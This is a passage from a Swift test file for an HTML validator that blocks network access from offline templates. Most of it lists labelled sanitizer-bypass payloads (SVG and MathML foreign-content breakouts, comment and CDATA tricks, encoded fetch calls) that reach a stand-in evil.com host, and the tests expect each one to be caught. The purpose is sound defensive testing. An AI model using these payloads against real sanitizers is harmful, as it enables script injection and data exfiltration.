        // Inert HTML RCDATA (outside SVG/MathML) must NOT false-positive on valid offline templates (ASTRA5-1).
        #expect(HTMLMotionValidator.violations(in: #"<textarea readonly><script>fetch('/demo')</script></textarea>"#).isEmpty)
        #expect(HTMLMotionValidator.violations(in: #"<title><img src="https://example.com/inert.png"></title>"#).isEmpty)

        // All live WebKit foreign-content, split-construct, and RAWTEXT bypass payloads MUST be caught (NEON5-1 / ASTRA4-1).
        let payloads: [(String, String)] = [
            ("SVG title with img", #"<svg><title><img src="https://evil.com/a.png"></title></svg>"#),
            ("SVG title with script", #"<svg><title><script>fetch("https://evil.com")</script></title></svg>"#),
            ("SVG textarea with script", #"<svg><textarea><script>fetch("https://evil.com")</script></textarea></svg>"#),
            ("Self-closing SVG title before second titled SVG", #"<svg><title/><image xlink:href="https://evil.com/svg.png"/></svg><svg><title>label</title></svg>"#),
            ("Self-closing SVG title before closing title", #"<svg><title/><image xlink:href="https://evil.com/svg.png"/></title></svg>"#),
            ("NEON5-1 #1: SVG title script containing </title>", #"<svg><title><script>var s = "</title>"; fetch("https://evil.com");</script></title></svg>"#),
            ("NEON5-1 #2: SVG title img attr containing </title>", #"<svg><title><img alt="</title>" src="https://evil.com/a.png"></title></svg>"#),
            ("NEON5-1 #3: SVG title style containing </title>", #"<svg><title><style>a{content:"</title>";background:url("https://evil.com/a.png")}</style></title></svg>"#),
            ("NEON5-1 #4: Self-closing SVG title before img alt=</title>", #"<svg><title/><img alt="</title>" src="https://evil.com/a.png"/></svg>"#),
            ("NEON5-1 #5: Earlier self-closing SVG title before script containing </title>", #"<svg><title/></svg><script>var s = "</title>"; fetch("https://evil.com");</script>"#),
            ("NEON5-1 #6: SVG textarea image attr containing </textarea>", #"<svg><textarea><image alt="</textarea>" xlink:href="https://evil.com/a.png"/></textarea></svg>"#),
            ("NEON5-1 #7: SVG title comment containing </title> before img", #"<svg><title><!--</title><script type="application/json">--><img src="https://evil.com/a.png"></title></svg>"#),
            ("Unclosed comment inside iframe", #"<iframe><!--</iframe><script>fetch("https://evil.com")</script>"#),
            ("Unclosed comment inside xmp", #"<xmp><!--</xmp><script>fetch("https://evil.com")</script>"#),
            ("Unclosed comment inside noembed", #"<noembed><!--</noembed><img src="https://evil.com/x.png">"#),
            ("Unclosed comment inside noframes", #"<noframes><!--</noframes><script>fetch("https://evil.com")</script>"#),
            ("Unclosed comment inside noscript", #"<noscript><!--</noscript><img src="https://evil.com/x.png">"#),
            // NEON6-1: unquoted attribute ending in `/` is NOT self-closing.
            ("NEON6-1: unquoted / on svg", #"<svg x=/><title><img src="https://evil.com/a.png"></title></svg>"#),
            ("NEON6-1: unquoted / on svg script", #"<svg><script x=/>fetch("https://evil.com")</script></svg>"#),
            ("NEON6-1: unquoted / on svg style", #"<svg><style x=/>body{background:url("https://evil.com/a.png")}</style></svg>"#),
            // NEON6-2: WHATWG §13.2.4 / §13.2.6 foreign-content & integration-point exact rules.
            ("NEON6-2 #1a: main is NOT breakout in svg", #"<svg><main><title><img src="https://evil.com/a.png"></title></main></svg>"#),
            ("NEON6-2 #1b: font with color breaks out of svg", #"<svg><font color="x"><textarea><!--</textarea><script>fetch("https://evil.com")</script>"#),
            ("NEON6-2 #1c: closing </p> breaks out of svg", #"<svg></p><textarea><!--</textarea><script>fetch("https://evil.com")</script></svg>"#),
            ("NEON6-2 #1d: closing </br> breaks out of svg", #"<svg></br><textarea><!--</textarea><script>fetch("https://evil.com")</script></svg>"#),
            ("NEON6-2 #2: MathML mtext integration point", #"<math><mtext><textarea><!--</textarea><script>fetch("https://evil.com")</script></mtext></math>"#),
            ("NEON6-2 #3a: math inside svg stays svg", #"<svg><math><title><textarea><!--</textarea><script>fetch("https://evil.com")</script></title></math></svg>"#),
            ("NEON6-2 #3b: annotation-xml inside svg->math stays svg", #"<svg><math><annotation-xml encoding="text/html"><title><img src="https://evil.com/a.png"></title></annotation-xml></math></svg>"#),
            ("NEON6-2 #4a: mismatched </title> inside foreignObject", #"<svg><foreignObject></title><textarea><!--</textarea><script>fetch("https://evil.com")</script></foreignObject></svg>"#),
            ("NEON6-2 #4b: nested HTML desc inside svg desc", #"<svg><desc><desc></desc><textarea><!--</textarea><script>fetch("https://evil.com")</script></desc></svg>"#),
            ("NEON6-2 #5a: entity-encoded annotation-xml encoding", #"<math><annotation-xml encoding="text&#x2f;html"><textarea><!--</textarea><script>fetch("https://evil.com")</script></annotation-xml></math>"#),
            ("NEON6-2 #5b: untrimmed annotation-xml encoding is not HTML integration", #"<math><annotation-xml encoding=" text/html "><title><img src="https://evil.com/a.png"></title></annotation-xml></math>"#),
            ("NEON6-2 #5c: duplicate encoding first wins", #"<math><annotation-xml encoding="other" encoding="text/html"><title><img src="https://evil.com/a.png"></title></annotation-xml></math>"#),
            ("SVG style data-state breakout img", #"<svg><style><img src="https://evil.com/a.png"></style></svg>"#),
            // Cycle 7 regressions & WHATWG §13.2.5 / §13.2.6 exact parity cases (C7-1..C7-8 / NEON7-1..NEON7-5).
            ("C7-6 / NEON7-1: nested svg retains outer svg", #"<svg><svg></svg><title><img src="https://evil.com/a.png"></title></svg>"#),
            ("C7-6 / NEON7-1: nested math retains outer math", #"<math><math></math><title><img src="https://evil.com/a.png"></title></math>"#),
            ("C7-5 / NEON7-2: vertical tab does not terminate unquoted svg attr", "<svg x=a\u{000B}/><title><img src=\"https://evil.com/a.png\"></title></svg>"),
            ("C7-5 / NEON7-2: vertical tab does not self-close svg script", "<svg><script x=a\u{000B}/>fetch(\"https://evil.com\")</script></svg>"),
            ("C7-5 / NEON7-2: vertical tab does not terminate html script close tag", "<script>var x = \"</script\u{000B}>\"; fetch(\"https://evil.com\");</script>"),
            ("C7-2 / NEON7-3a: HTML non-void <desc/> ignores self-closing inside svg desc", #"<svg><desc><desc/></desc><textarea><!--</textarea><script>fetch("https://evil.com")</script></desc></svg>"#),
            ("C7-2 / NEON7-3b: open HTML div blocks </desc> inside svg desc", #"<svg><desc><div></desc><textarea><!--</textarea><script>fetch("https://evil.com")</script></div></desc></svg>"#),
            ("C7-2 / NEON7-3b: open HTML div blocks </svg> inside svg desc", #"<svg><desc><div></svg></div></desc><title><img src="https://evil.com/a.png"></title></svg>"#),
            ("C7-3 / NEON7-3c: mglyph inside MathML mtext stays MathML foreign", #"<math><mtext><mglyph><title><img src="https://evil.com/a.png"></title></mglyph></mtext></math>"#),
            ("C7-3 / NEON7-3c: malignmark inside MathML mi stays MathML foreign", #"<math><mi><malignmark><title><img src="https://evil.com/a.png"></title></malignmark></mi></math>"#),
            ("C7-3 / NEON7-3d: svg inside MathML annotation-xml without encoding enters SVG", #"<math><annotation-xml><svg><title><textarea><!--</textarea><script>fetch("https://evil.com")</script></title></svg></annotation-xml></math>"#),
            ("C7-4 / NEON7-3e: uppercase &SOL; is not decoded in annotation-xml encoding", #"<math><annotation-xml encoding="text&SOL;html"><title><img src="https://evil.com/a.png"></title></annotation-xml></math>"#),
            ("C7-7 / NEON7-4: foreign style after nested style closure", #"<svg><style><style></style>body{background:url("https://evil.com/a.png")}</style></svg>"#),
            ("C7-7 / NEON7-4: foreign style after comment containing </style>", #"<svg><style><!--</style>-->body{background:url("https://evil.com/a.png")}</style></svg>"#),
            ("C7-7 / NEON7-4: foreign style after tag attr containing </style>", #"<svg><style><g a="</style>"/>body{background:url("https://evil.com/a.png")}</style></svg>"#),
            ("C7-7 / NEON7-4: foreign style entity-encoded CSS url()", #"<svg><style>body{background:url&#x28;"https&#x3a;//evil.com/a.png"&#x29;}</style></svg>"#),
            ("C7-7 / NEON7-4: foreign style CDATA CSS url()", #"<svg><style><![CDATA[body{background:url("https://evil.com/a.png")}]]></style></svg>"#),
            ("C7-8 / NEON7-4: foreign JSON script breakout img", #"<svg><script type="application/json"><img src="https://evil.com/a.png"></script></svg>"#),
            ("C7-8 / NEON7-4: foreign script breakout img", #"<svg><script><img src="https://evil.com/a.png"></script></svg>"#),
            ("C7-8 / NEON7-4: foreign script comment containing </script>", #"<svg><script><!--</script>-->fetch("https://evil.com")</script></svg>"#),
            ("C7-8 / NEON7-4: foreign script entity-encoded fetch", #"<svg><script>&#x66;etch("https&#x3a;//evil.com")</script></svg>"#),
            ("C7-8 / NEON7-4: foreign script CDATA fetch", #"<svg><script><![CDATA[fetch("https://evil.com")]]></script></svg>"#),
            ("NEON7-5: foreign CDATA hides <!--", #"<svg><![CDATA[<!--]]><script>fetch("https://evil.com")</script></svg>"#),
            ("NEON7-5: foreign CDATA hides </svg>", #"<svg><![CDATA[</svg>]]><title><img src="https://evil.com/a.png"></title></svg>"#),
            ("NEON7-5: bogus comment <? ends at first >", #"<?<!--x><script>fetch("https://evil.com")</script>"#),
            ("NEON7-5: bogus comment <! ends at first >", #"<!x<!--y><script>fetch("https://evil.com")</script>"#),
            ("NEON7-5: bogus comment </1 ends at first >", #"</1<!--y><script>fetch("https://evil.com")</script>"#),
        ]

        for (label, html) in payloads {
            let found = HTMLMotionValidator.violations(in: html)
            #expect(!found.isEmpty, "Expected violation for \(label)")
        }

        // MathML text integration & HTML integration inert HTML RCDATA must NOT false-positive (Astra Cycle 6 #3, C7-2, C7-7).
        #expect(HTMLMotionValidator.violations(in: #"<math><mtext><textarea readonly><script>fetch('/demo')</script></textarea></mtext></math>"#).isEmpty)
        #expect(HTMLMotionValidator.violations(in: #"<math><annotation-xml encoding="text&#x2f;html"><textarea readonly><script>fetch('/demo')</script></textarea></annotation-xml></math>"#).isEmpty)
        #expect(HTMLMotionValidator.violations(in: #"<svg><desc><desc/></desc><textarea><img src="https://example.com/inert.png"></textarea></svg>"#).isEmpty)
        #expect(HTMLMotionValidator.violations(in: #"<svg><![CDATA[<img src="https://example.com/cdata-text.png">]]></svg>"#).isEmpty)
        #expect(HTMLMotionValidator.violations(in: #"<svg><style><![CDATA[<img src="https://example.com/cdata-text.png">]]></style></svg>"#).isEmpty)
        // WHATWG §13.2.5.32: leading '=' starts an attribute name, so `<svg =/>` IS self-closing while `<svg ==/>` is NOT.
        #expect(HTMLMotionValidator.violations(in: #"<svg =/><textarea readonly><script>fetch('/demo')</script></textarea>"#).isEmpty)
        #expect(!HTMLMotionValidator.violations(in: #"<svg ==/><title><img src="https://evil.com/a.png"></title></svg>"#).isEmpty)

        // O(N) guard: unmatched end tags, malformed CSS url( tokens (C7-1), nested foreign `<style>`, & unclosed tags complete linearly.
        let pathologicalUnmatched = String(repeating: "<math><mtext>", count: 4_000) + String(repeating: "</svg>", count: 4_000)
        #expect(HTMLMotionValidator.violations(in: pathologicalUnmatched).isEmpty)
        let pathologicalForeignStyle = "<svg>" + String(repeating: "<style>", count: 4_000) + "</svg>"
        #expect(HTMLMotionValidator.violations(in: pathologicalForeignStyle).isEmpty)
        let pathologicalCSSURL = "<style>" + String(repeating: "url(a ", count: 16_000) + "url(//a)</style>"
        #expect(!HTMLMotionValidator.violations(in: pathologicalCSSURL).isEmpty)
        let pathologicalForeignCSSURL = "<svg><style>" + String(repeating: "url( ", count: 16_000) + "a</style></svg>"
        #expect(HTMLMotionValidator.violations(in: pathologicalForeignCSSURL).isEmpty)
        let pathologicalHTML = String(repeating: "<title>", count: 20_000)
        #expect(HTMLMotionValidator.violations(in: pathologicalHTML).isEmpty)
        let pathologicalSVG = "<svg>" + String(repeating: "<title/>", count: 5_000) + #"<img src="https://evil.com/end.png"></svg>"#
        #expect(!HTMLMotionValidator.violations(in: pathologicalSVG).isEmpty)
    }

    // MARK: - Pixel Inspection Helpers

    private func renderToRGBABytes(_ image: CIImage, width: Int, height: Int) throws -> [UInt8] {
        let context = CIContext(options: [.useSoftwareRenderer: false])
        let colorSpace = CGColorSpaceCreateDeviceRGB()
        var bytes = [UInt8](repeating: 0, count: width * height * 4)
        context.render(
            image,
            toBitmap: &bytes,
            rowBytes: width * 4,
            bounds: CGRect(x: 0, y: 0, width: CGFloat(width), height: CGFloat(height)),
            format: .RGBA8,
            colorSpace: colorSpace
        )
        return bytes
    }

    private func alphaAt(x: Int, y: Int, width: Int, rgba: [UInt8]) -> UInt8 {
        let index = (y * width + x) * 4 + 3
        return rgba[index]
    }

    private func meanAbsolutePixelDifference(_ lhs: [UInt8], _ rhs: [UInt8]) -> Double {
        guard lhs.count == rhs.count, !lhs.isEmpty else { return 0 }
        var totalDiff: Int = 0
        for i in 0..<lhs.count {
            totalDiff += abs(Int(lhs[i]) - Int(rhs[i]))
        }
        return Double(totalDiff) / Double(lhs.count)
    }
}
